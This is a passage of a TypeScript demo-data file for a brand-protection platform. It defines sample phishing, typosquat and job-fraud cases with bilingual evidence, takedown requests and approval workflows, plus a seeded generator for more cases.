    { id: "e4", at: "2026-11-21T06:23:00Z", actorKind: "system", actor: "Escalation engine", action: "Identity-exploitation escalation raised — 30 minute hold started", actionAr: "رُفع تصعيد استغلال هوية — بدأ انتظار ثلاثين دقيقة" },
  ],
  comments: [],
};

/* ── Hero case 4 — fraudulent job page (M2) ───────────────────────────── */

const CASE_4: Case = {
  id: "c-0090",
  ref: "AN-2611-0090",
  tenantId: "t-alnoor",
  identifier: "alnoorbank-careers.co",
  severity: "medium",
  state: "investigating",
  abuseType: "job_fraud",
  hostingState: "live_content",
  source: "ct",
  milestone: "M2",
  firstDetected: "2026-11-20T11:30:00Z",
  lastSeen: "2026-11-21T08:30:00Z",
  detections: 5,
  assignee: "Noura Al-Qahtani",
  score: 54,
  scoreMax: 130,
  factors: [
    { id: "f-job-kw", label: "Brand name with recruitment terminology", labelAr: "اسم العلامة مع مصطلحات توظيف", weight: 18, detail: "Matched: \"careers\", \"apply now\", \"HR department\".", detailAr: "مطابقة: «وظائف»، «تقدّم الآن»، «إدارة الموارد البشرية»." },
    { id: "f-external-channel", label: "External contact channel for applicants", labelAr: "قناة تواصل خارجية للمتقدّمين", weight: 16, detail: "WhatsApp number, not a tenant-owned channel.", detailAr: "رقم واتساب لا يملكه العميل." },
    { id: "f-brand-title", label: "Brand name in page title and body text", labelAr: "اسم العلامة في عنوان الصفحة ونصها", weight: 10 },
    { id: "f-age", label: "Domain registered within the last 30 days", labelAr: "النطاق مُسجَّل خلال الثلاثين يوماً الماضية", weight: 10 },
  ],
  evidence: evidenceSet("AN-2611-0090", "2026-11-20T11:32:44Z", 4440),
  whois: {
    registrar: "Tucows Domains Inc. (IANA 69)",
    registrant: "Privacy service provided by Withheld for Privacy ehf",
    registeredAt: "2026-11-02T13:20:00Z",
    nameservers: ["ns-cloud-b1.googledomains.com", "ns-cloud-b2.googledomains.com"],
    ip: "34.102.136.180",
    asn: "AS15169 Google LLC",
    country: "United States",
    mx: true,
    certIssuer: "Google Trust Services WE1",
    certFirstSeen: "2026-11-20T10:58:00Z",
    redirectChain: ["https://alnoorbank-careers.co/"],
    finalUrl: "https://alnoorbank-careers.co/vacancies",
  },
  visual: { phash: 24, clip: 0.61, reference: "alnoor-careers-reference.png" },
  agentRuns: [],
  events: [
    { id: "e1", at: "2026-11-20T11:30:00Z", actorKind: "system", actor: "CT monitor", action: "Candidate raised — combosquat with recruitment keyword", actionAr: "رُفع مرشَّح — نطاق مركّب بكلمة توظيف" },
    { id: "e2", at: "2026-11-20T12:05:00Z", actorKind: "user", actor: "Noura Al-Qahtani", action: "Opened investigation — verifying whether the vacancies are genuine reposts", actionAr: "فتحت تحقيقاً — للتحقق مما إذا كانت الوظائف إعادة نشر حقيقية", from: "triaged", to: "investigating" },
  ],
  comments: [],
  agentEnrichmentMissing: true,
};

/* ── Hero case 5 — a successful removal, for the outcome story ────────── */

const CASE_5: Case = {
  id: "c-0074",
  ref: "AN-2611-0074",
  tenantId: "t-alnoor",
  identifier: "alnoor-verify.app",
  severity: "high",
  state: "resolved_removed",
  abuseType: "cloned_login",
  hostingState: "unregistered",
  source: "ct",
  milestone: "M1",
  firstDetected: "2026-11-12T04:18:00Z",
  lastSeen: "2026-11-18T22:00:00Z",
  detections: 22,
  assignee: "Omar Siddiqui",
  score: 88,
  scoreMax: 130,
  factors: [
    { id: "f-cred-form", label: "Live credential input form with brand similarity", labelAr: "نموذج إدخال بيانات دخول نشط مع تشابه مع العلامة", weight: 30, mandatory: true },
    { id: "f-visual", label: "Visual similarity to reference login page", labelAr: "تشابه بصري مع صفحة الدخول المرجعية", weight: 25 },
    { id: "f-form-offhost", label: "Form action posts to an unrelated third-party host", labelAr: "النموذج يُرسل إلى مُضيف خارجي غير ذي صلة", weight: 15 },
    { id: "f-age", label: "Domain registered within the last 7 days", labelAr: "النطاق مُسجَّل خلال الأيام السبعة الماضية", weight: 12 },
  ],
  evidence: evidenceSet("AN-2611-0074", "2026-11-12T04:20:12Z", 4120),
  whois: {
    registrar: "Namecheap, Inc. (IANA 1068)",
    registrant: null,
    registeredAt: "2026-11-10T08:02:00Z",
    nameservers: ["dana.ns.cloudflare.com", "rob.ns.cloudflare.com"],
    ip: "—",
    asn: "—",
    country: "—",
    mx: false,
    certIssuer: "Let's Encrypt R11",
    certFirstSeen: "2026-11-11T19:40:00Z",
    redirectChain: [],
    finalUrl: "https://alnoor-verify.app/signin",
  },
  visual: { phash: 8, clip: 0.91, reference: "alnoor-retail-login-2026Q3.png" },
  campaignId: "camp-kv-relay",
  agentRuns: [],
  takedown: {
    id: "td-0074",
    provider: "Namecheap, Inc.",
    playbook: "registrar/namecheap/phishing-v2",
    channel: "email",
    state: "removed",
    subject: "Phishing — credential harvesting at alnoor-verify.app (ref AN-2611-0074)",
    subjectAr: "تصيّد — سرقة بيانات دخول في alnoor-verify.app (المرجع AN-2611-0074)",
    body: "Submitted 12 Nov 2026, suspended by the registrar 15 Nov 2026. Removal confirmed by re-verification on 18 Nov 2026.",
    bodyAr: "أُرسل في ١٢ نوفمبر ٢٠٢٦، وأوقفه المُسجِّل في ١٥ نوفمبر ٢٠٢٦. وتأكّدت الإزالة بإعادة التحقق في ١٨ نوفمبر ٢٠٢٦.",
    draftedBy: "Omar Siddiqui",
    draftedAt: "2026-11-12T05:40:00Z",
    approvedBy: "Layla Al-Harbi",
    submittedAt: "2026-11-12T06:10:00Z",
    daysOpen: 3,
    escalateAfterDays: 5,
    sandbox: false,
    manifest: [],
  },
  events: [
    { id: "e1", at: "2026-11-12T04:18:00Z", actorKind: "system", actor: "CT monitor", action: "Candidate raised from certificate transparency log", actionAr: "رُفع مرشَّح من سجل شفافية الشهادات" },
    { id: "e2", at: "2026-11-12T06:10:00Z", actorKind: "system", actor: "Mail gateway", action: "Submitted to the registrar abuse address", actionAr: "أُرسل إلى عنوان الإساءة لدى المُسجِّل", to: "submitted" },
    { id: "e3", at: "2026-11-15T09:22:00Z", actorKind: "system", actor: "Mail gateway", action: "Provider reply: domain suspended", actionAr: "رد المزوّد: تم إيقاف النطاق", to: "under_review" },
    { id: "e4", at: "2026-11-18T22:00:00Z", actorKind: "system", actor: "Re-verification worker", action: "Content confirmed gone — resolution set from observed state", actionAr: "تأكّد زوال المحتوى — حُدِّدت النتيجة من الحالة المرصودة", from: "under_review", to: "resolved_removed" },
    { id: "e5", at: "2026-11-19T07:30:00Z", actorKind: "user", actor: "Hessa Al-Mutairi", action: "Remediation confirmed by the tenant", actionAr: "أكّد العميل المعالجة" },
  ],
  comments: [],
  remediationConfirmedBy: "Hessa Al-Mutairi",
  remediationConfirmedAt: "2026-11-19T07:30:00Z",
};

/* ── Hero case 6 — exists to make four-eyes demonstrable ────────────────
 * Drafted by Layla Al-Harbi, who is also the signed-in approver. Without a
 * case in this shape the separation-of-duties control can never be *seen*
 * in a demo: every other pending draft has a different author, so the
 * approve button is always enabled. Here it is refused, in words, on screen.
 * Keep this case whenever the demo data is regenerated. */

const CASE_6: Case = {
  id: "c-0094",
  ref: "TP-2611-0094",
  tenantId: "t-tahweel",
  identifier: "tahweel-pay-verify.com",
  severity: "high",
  state: "pending_approval",
  abuseType: "cloned_login",
  hostingState: "live_login_form",
  source: "nrd",
  milestone: "M1",
  firstDetected: "2026-11-20T18:42:00Z",
  lastSeen: "2026-11-21T08:42:00Z",
  detections: 4,
  assignee: "Layla Al-Harbi",
  score: 87,
  scoreMax: 130,
  factors: [
    {
      id: "f-cred-form",
      label: "Live credential input form with brand similarity",
      labelAr: "نموذج إدخال بيانات دخول نشط مع تشابه مع العلامة",
      weight: 30,
      mandatory: true,
    },
    {
      id: "f-visual",
      label: "Visual similarity to reference login page",
      labelAr: "تشابه بصري مع صفحة الدخول المرجعية",
      weight: 25,
      detail: "pHash distance 11; CLIP cosine 0.87",
      detailAr: "مسافة البصمة ١١؛ تشابه CLIP ٠٫٨٧",
    },
    {
      id: "f-form-offhost",
      label: "Form action posts to an unrelated third-party host",
      labelAr: "النموذج يُرسل إلى مُضيف خارجي غير ذي صلة",
      weight: 15,
    },
    {
      id: "f-age",
      label: "Domain registered within the last 7 days",
      labelAr: "النطاق مُسجَّل خلال الأيام السبعة الماضية",
      weight: 12,
    },
    {
      id: "f-mx",
      label: "Mail exchange records present",
      labelAr: "وجود سجلات تبادل بريد",
      weight: 8,
    },
  ],
  evidence: evidenceSet("TP-2611-0094", "2026-11-20T18:44:30Z", 4455),
  whois: {
    registrar: "Dynadot LLC (IANA 472)",
    registrant: null,
    registeredAt: "2026-11-19T21:05:00Z",
    nameservers: ["ns1.dynadot.com", "ns2.dynadot.com"],
    ip: "162.255.119.40",
    asn: "AS22612 Namecheap, Inc.",
    country: "United States",
    mx: true,
    certIssuer: "Let's Encrypt R11",
    certFirstSeen: "2026-11-20T17:58:00Z",
    redirectChain: [
      "https://tahweel-pay-verify.com/",
      "https://tahweel-pay-verify.com/account/signin",
    ],
    finalUrl: "https://tahweel-pay-verify.com/account/signin",
  },
  visual: { phash: 11, clip: 0.87, reference: "tahweel-app-login-2026Q3.png" },
  agentRuns: [],
  takedown: {
    id: "td-0094",
    provider: "Dynadot LLC",
    playbook: "registrar/dynadot/phishing-v1",
    channel: "email",
    state: "pending_approval",
    subject:
      "Phishing — credential harvesting at tahweel-pay-verify.com (ref TP-2611-0094)",
    subjectAr:
      "تصيّد — سرقة بيانات دخول في tahweel-pay-verify.com (المرجع TP-2611-0094)",
    body: `Abuse Team,

We act as an authorised brand protection agent for Tahweel Pay, a licensed payments provider, under a signed authorisation dated 14 March 2026 (reference BSA-TAHWEEL-2026-01).

The domain tahweel-pay-verify.com, registered through Dynadot on 19 November 2026, serves a page reproducing our client's account sign-in screen and posting the submitted credentials to a host unconnected to our client. We captured the page at 18:44 UTC on 20 November 2026; the attached evidence set and its SHA-256 manifest are included below.

We request suspension of the domain under your Acceptable Use Policy provisions prohibiting phishing.`,
    bodyAr: `فريق الإساءة،

نعمل كوكيل مُفوَّض لحماية العلامة التجارية لصالح «تحويل باي»، وهي جهة مرخَّصة لتقديم خدمات المدفوعات، بموجب تفويض موقّع بتاريخ ١٤ مارس ٢٠٢٦ (المرجع BSA-TAHWEEL-2026-01).

يقدّم النطاق tahweel-pay-verify.com، المُسجَّل عبر Dynadot في ١٩ نوفمبر ٢٠٢٦، صفحة تنسخ شاشة الدخول إلى الحساب الخاصة بعميلنا وتُرسل بيانات الدخول المُدخلة إلى مُضيف لا صلة له بعميلنا. وقد التقطنا الصفحة في الساعة ١٨:٤٤ بالتوقيت العالمي من يوم ٢٠ نوفمبر ٢٠٢٦، ومجموعة الأدلة المرفقة وقائمة بصماتها مُدرجة أدناه.

ونطلب إيقاف النطاق بموجب أحكام سياسة الاستخدام المقبول لديكم التي تحظر التصيّد.`,
    draftedBy: "Layla Al-Harbi",
    draftedAt: "2026-11-21T07:10:00Z",
    escalateAfterDays: 5,
    sandbox: false,
    manifest: [
      {
        evidenceId: "TP-2611-0094-ev01",
        label: "Full-page screenshot",
        labelAr: "لقطة الصفحة كاملة",
        sha256: hash("TP-2611-0094:screenshot_full:2026-11-20T18:44:30Z"),
      },
      {
        evidenceId: "TP-2611-0094-ev03",
        label: "Rendered DOM",
        labelAr: "بنية الصفحة المُصيَّرة",
        sha256: hash("TP-2611-0094:dom:2026-11-20T18:44:30Z"),
      },
      {
        evidenceId: "TP-2611-0094-ev05",
        label: "RDAP record",
        labelAr: "سجل RDAP",
        sha256: hash("TP-2611-0094:rdap:2026-11-20T18:44:30Z"),
      },
    ],
  },
  events: [
    {
      id: "e1",
      at: "2026-11-20T18:42:00Z",
      actorKind: "system",
      actor: "NRD ingest",
      action: "Matched permutation: combosquat with keyword \"verify\"",
      actionAr: "طابق صيغة: نطاق مركّب بكلمة «verify»",
    },
    {
      id: "e2",
      at: "2026-11-21T06:55:00Z",
      actorKind: "user",
      actor: "Layla Al-Harbi",
      action: "Confirmed as abusive",
      actionAr: "أكّدت أنها مُنتهِكة",
      from: "investigating",
      to: "confirmed",
    },
    {
      id: "e3",
      at: "2026-11-21T07:10:00Z",
      actorKind: "user",
      actor: "Layla Al-Harbi",
      action: "Drafted takedown and submitted for approval",
      actionAr: "أعدّت مسودة الإزالة وأرسلتها للموافقة",
      from: "confirmed",
      to: "pending_approval",
    },
  ],
  comments: [
    {
      id: "cm1",
      at: "2026-11-21T07:11:40Z",
      author: "Layla Al-Harbi",
      role: "approver",
      visibility: "internal",
      body: "I drafted this one myself, so it needs a second approver. Flagging to Omar.",
      bodyAr: "أعدّيت هذه المسودة بنفسي، لذا تحتاج إلى مُعتمِد ثانٍ. أُحيلها إلى عمر.",
    },
  ],
};

export const HERO_CASES = [CASE_1, CASE_2, CASE_3, CASE_4, CASE_5, CASE_6];

/* ── Generated supporting volume ─────────────────────────────────────────
 * Lighter detail, but consistent with the hero cases so filters, counts and
 * charts all agree. Deterministic: the same list every render. */

const IDENT_PATTERNS: Array<[string, AbuseType, HostingState]> = [
  ["{b}-login-sa.com", "cloned_login", "live_login_form"],
  ["{b}bank-secure.net", "phishing", "live_login_form"],
  ["{b}-online.com.sa", "typosquat", "parked"],
  ["{b}nbank.com", "typosquat", "registered_no_dns"],
  ["{b}-support.help", "combosquat", "live_content"],
  ["secure-{b}.co", "combosquat", "live_login_form"],
  ["{b}bnk.com", "typosquat", "parked"],
  ["{b}-pay.link", "phishing", "live_content"],
  ["my{b}bank.net", "typosquat", "parked"],
  ["{b}bank.app", "cloned_login", "live_content"],
  ["{b}-account-verify.com", "phishing", "live_login_form"],
  ["{b}bamk.com", "typosquat", "unregistered"],
  ["{b}-careers-sa.com", "job_fraud", "live_content"],
  ["{b}bank-help.site", "combosquat", "parked"],
  ["www-{b}bank.com", "typosquat", "redirects_to_legitimate"],
  ["{b}bank-update.info", "phishing", "live_content"],
  ["{b}capital-invest.co", "combosquat", "live_content"],
  ["{b}-mobile.app", "cloned_login", "live_login_form"],
  ["{b}bank.cloud", "parked", "parked"],
  ["{b}-sa.net", "typosquat", "registered_no_dns"],
  ["facebook.com/{b}.official.sa", "social_impersonation", "live_content"],
  ["instagram.com/{b}_support", "social_impersonation", "live_content"],
  ["facebook.com/{b}.rewards", "social_impersonation", "live_content"],
];

const BRANDS: Record<string, string> = {
  "t-alnoor": "alnoor",
  "t-tahweel": "tahweel",
  "t-masar": "almasar",
  "t-saafi": "saafi",
};

const REGISTRARS = [
  "Namecheap, Inc. (IANA 1068)",
  "Hostinger Operations UAB (IANA 1636)",
  "Tucows Domains Inc. (IANA 69)",
  "GoDaddy.com, LLC (IANA 146)",
  "Dynadot LLC (IANA 472)",
  "NameSilo, LLC (IANA 1479)",
];

const ASNS = [
  "AS13335 Cloudflare, Inc.",
  "AS47583 Hostinger International",
  "AS15169 Google LLC",
  "AS16509 Amazon.com, Inc.",
  "AS14061 DigitalOcean, LLC",
];

const STATES_BY_WEIGHT: CaseState[] = [
  "new", "new", "new",
  "triaged", "triaged",
  "investigating", "investigating",
  "confirmed",
  "takedown_drafted",
  "pending_approval",
  "submitted", "submitted",
  "under_review",
  "resolved_removed", "resolved_removed", "resolved_removed",
  "closed_false_positive",
  "closed_no_action",
  "reopened",
];

/** Simple LCG so the generated set is identical on every render. */
function rng(seed: number) {
  let s = seed >>> 0;
  return () => {
    s = (s * 1664525 + 1013904223) >>> 0;
    return s / 0x100000000;
  };
}

function severityFor(abuse: AbuseType, hosting: HostingState): Severity {
  if (hosting === "live_login_form") return abuse === "phishing" ? "critical" : "high";
  if (abuse === "social_impersonation") return "high";
  if (abuse === "job_fraud") return "medium";
  if (hosting === "live_content") return "medium";
  if (hosting === "parked" || hosting === "registered_no_dns") return "low";
  return "informational";
}

/** Short provider-facing subject lines for generated cases. The hero cases
 *  carry full hand-written prose; these only need to look plausible in a
 *  pipeline table. */
function t_abuseSubject(abuse: AbuseType): string {
  switch (abuse) {
    case "phishing":
      return "Phishing — credential harvesting";
    case "cloned_login":
      return "Phishing — cloned login page";
    case "job_fraud":
      return "Fraud — fake recruitment page";
    case "social_impersonation":
      return "Impersonation — brand account";
    case "executive_impersonation":
      return "Impersonation — executive account";
    case "homoglyph":
      return "Abuse — homoglyph domain";
    default:
      return "Trademark abuse — look-alike domain";
  }
}

function t_abuseSubjectAr(abuse: AbuseType): string {
  switch (abuse) {
    case "phishing":
      return "تصيّد — سرقة بيانات دخول";
    case "cloned_login":
      return "تصيّد — صفحة دخول منسوخة";
    case "job_fraud":
      return "احتيال — صفحة توظيف مزيفة";
    case "social_impersonation":
      return "انتحال — حساب علامة";
    case "executive_impersonation":
      return "انتحال — حساب شخصية قيادية";
    case "homoglyph":
      return "إساءة — نطاق بحروف متشابهة";
    default:
      return "إساءة علامة تجارية — نطاق مشابه";
  }
}

function generated(): Case[] {
  const out: Case[] = [];
  const rand = rng(20261121);
  let n = 100;

  for (const tenant of Object.keys(BRANDS)) {
    const brand = BRANDS[tenant];
    const count = tenant === "t-alnoor" ? 29 : tenant === "t-tahweel" ? 17 : tenant === "t-masar" ? 10 : 4;

    for (let i = 0; i < count; i++) {
      const [pattern, abuse, hosting] = IDENT_PATTERNS[(i * 7 + n) % IDENT_PATTERNS.length];
      const identifier = pattern.replace("{b}", brand);
      const state = STATES_BY_WEIGHT[Math.floor(rand() * STATES_BY_WEIGHT.length)];
      const severity = severityFor(abuse, hosting);
      const daysAgo = 1 + Math.floor(rand() * 44);
      const firstDetected = new Date(
        Date.UTC(2026, 10, 21, 9, 0, 0) - daysAgo * 86_400_000 - Math.floor(rand() * 20) * 3_600_000,
      ).toISOString();
      const lastSeenOffset = ["resolved_removed", "closed_false_positive", "closed_no_action"].includes(state)
        ? Math.floor(rand() * 8) * 86_400_000
        : Math.floor(rand() * 10) * 3_600_000;
      const lastSeen = new Date(
        Math.min(
          Date.UTC(2026, 10, 21, 9, 30, 0),
          new Date(firstDetected).getTime() + 86_400_000 + lastSeenOffset,
        ),
      ).toISOString();
      const ref = `${brand.slice(0, 2).toUpperCase()}-2611-0${n}`;
      const isSocial = identifier.includes("facebook.com") || identifier.includes("instagram.com");
      const milestone: Milestone = isSocial ? "M2" : abuse === "job_fraud" ? "M2" : "M1";
      const source: DetectionSource = isSocial ? "meta" : rand() > 0.5 ? "ct" : "nrd";
      const score = Math.round(
        { critical: 100, high: 82, medium: 52, low: 28, informational: 12 }[severity] +
          rand() * 14 - 7,
      );

      /* States from `takedown_drafted` onwards only exist because a takedown
         exists, so generate one to match. Without this the dataset is
         internally inconsistent — a case could sit in the approval queue
         with nothing to approve. */
      const TAKEDOWN_STATE: Partial<Record<CaseState, TakedownDraft["state"]>> = {
        takedown_drafted: "drafted",
        pending_approval: "pending_approval",
        submitted: "submitted",
        under_review: "under_review",
        resolved_removed: "removed",
        resolved_rejected: "rejected",
      };
      const tdState = TAKEDOWN_STATE[state];
      const drafter = ["Omar Siddiqui", "Noura Al-Qahtani", "Faisal Al-Dosari"][
        Math.floor(rand() * 3)
      ];
      const takedown: TakedownDraft | undefined = tdState
        ? {
            id: `td-${n}`,
            provider: isSocial ? "Meta Platforms, Inc." : REGISTRARS[Math.floor(rand() * REGISTRARS.length)],
            playbook: isSocial ? "platform/meta/impersonation-v1" : "registrar/generic/phishing-v1",
            channel: isSocial ? "api" : "email",
            state: tdState,
            subject: `${t_abuseSubject(abuse)} — ${identifier} (ref ${ref})`,
            subjectAr: `${t_abuseSubjectAr(abuse)} — ${identifier} (المرجع ${ref})`,
            body: "",
            bodyAr: "",
            draftedBy: drafter,
            draftedAt: new Date(new Date(firstDetected).getTime() + 5_400_000).toISOString(),
            approvedBy:
              tdState === "pending_approval" || tdState === "drafted" ? undefined : "Layla Al-Harbi",
            submittedAt:
              tdState === "pending_approval" || tdState === "drafted"
                ? undefined
                : new Date(new Date(firstDetected).getTime() + 9_000_000).toISOString(),
            daysOpen:
              tdState === "removed" || tdState === "rejected"
                ? 1 + Math.floor(rand() * 7)
                : undefined,
            escalateAfterDays: 5,
            sandbox: false,
            manifest: [],
          }
        : undefined;

      out.push({
        id: `c-${n}`,
        ref,
        tenantId: tenant,
        identifier,
        severity,
        state,
        abuseType: abuse,
        hostingState: hosting,
        source,
        milestone,
        firstDetected,
        lastSeen,
        detections: 1 + Math.floor(rand() * 18),
        assignee: rand() > 0.3 ? ["Omar Siddiqui", "Noura Al-Qahtani", "Faisal Al-Dosari"][Math.floor(rand() * 3)] : undefined,
        score,
        scoreMax: 130,
        factors: [
          {
            id: "f-gen-1",
            label: hosting === "live_login_form" ? "Live credential input form with brand similarity" : "Brand name in page title and body text",
            labelAr: hosting === "live_login_form" ? "نموذج إدخال بيانات دخول نشط مع تشابه مع العلامة" : "اسم العلامة في عنوان الصفحة ونصها",
            weight: hosting === "live_login_form" ? 30 : 10,
            mandatory: hosting === "live_login_form",
          },
          { id: "f-gen-2", label: "Domain registered within the last 30 days", labelAr: "النطاق مُسجَّل خلال الثلاثين يوماً الماضية", weight: 10 },
        ],
        evidence: hosting === "unregistered" ? [] : evidenceSet(ref, firstDetected, 3000 + n * 8),
        whois: {
          registrar: isSocial ? "—" : REGISTRARS[Math.floor(rand() * REGISTRARS.length)],
          registrant: rand() > 0.7 ? "Privacy service provided by Withheld for Privacy ehf" : null,
          registeredAt: firstDetected,
          nameservers: isSocial ? [] : ["ns1.dns-parking.com", "ns2.dns-parking.com"],
          ip: isSocial ? "—" : `${104 + Math.floor(rand() * 90)}.${Math.floor(rand() * 255)}.${Math.floor(rand() * 255)}.${Math.floor(rand() * 255)}`,
          asn: isSocial ? "—" : ASNS[Math.floor(rand() * ASNS.length)],
          country: isSocial ? "—" : ["Germany", "United States", "Netherlands", "Lithuania"][Math.floor(rand() * 4)],
          mx: rand() > 0.6,
          certIssuer: hosting === "unregistered" ? null : "Let's Encrypt R11",
          certFirstSeen: hosting === "unregistered" ? null : firstDetected,
          redirectChain: [],
          finalUrl: isSocial ? `https://${identifier}` : `https://${identifier}/`,
        },
        visual: {
          phash: Math.floor(rand() * 30),
          clip: Math.round((0.5 + rand() * 0.45) * 100) / 100,
          reference: "alnoor-retail-login-2026Q3.png",
        },
        agentRuns: [],
        takedown,
        events: [
          {
            id: "e1",
            at: firstDetected,
            actorKind: "system",
            actor: source === "ct" ? "CT monitor" : source === "nrd" ? "NRD ingest" : "Meta connector",
            action: "Candidate raised and scored",
            actionAr: "رُفع المرشَّح وتم تقييمه",
          },
        ],
        comments: [],
      });
      n++;
    }
  }
  return out;
}

export const ALL_CASES: Case[] = [...HERO_CASES, ...generated()];
